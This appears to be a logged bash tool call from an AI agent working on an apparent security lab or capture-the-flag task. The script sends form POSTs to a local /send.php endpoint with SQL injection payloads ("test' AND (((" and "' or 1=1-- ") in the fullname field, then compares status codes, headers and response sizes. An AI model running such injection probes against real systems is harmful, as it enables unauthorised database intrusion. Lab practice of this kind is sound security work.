# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse, time\n# 关键假设重检：也许 send.php 响应差异在 302 Location 或状态码有细微变化，我们记录全部原始头\ndef post_raw(body):\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=20)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); hdr=str(r.getheaders()); b=r.read().decode(errors='replace'); c.close()\n    return r.status, hdr, len(b)\nbase='email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t'\nfor label, body in [('base', base), ('broken', base.replace('test',\"test' AND (((\")), ('or1', base.replace('test',\"test' or 1=1-- \"))]:\n    s,h,l=post_raw(body)\n    print(label, s, l)\n    print(' ', h[:200])\nPY"},"identifier":"header_fingerprint_cmp"}
```

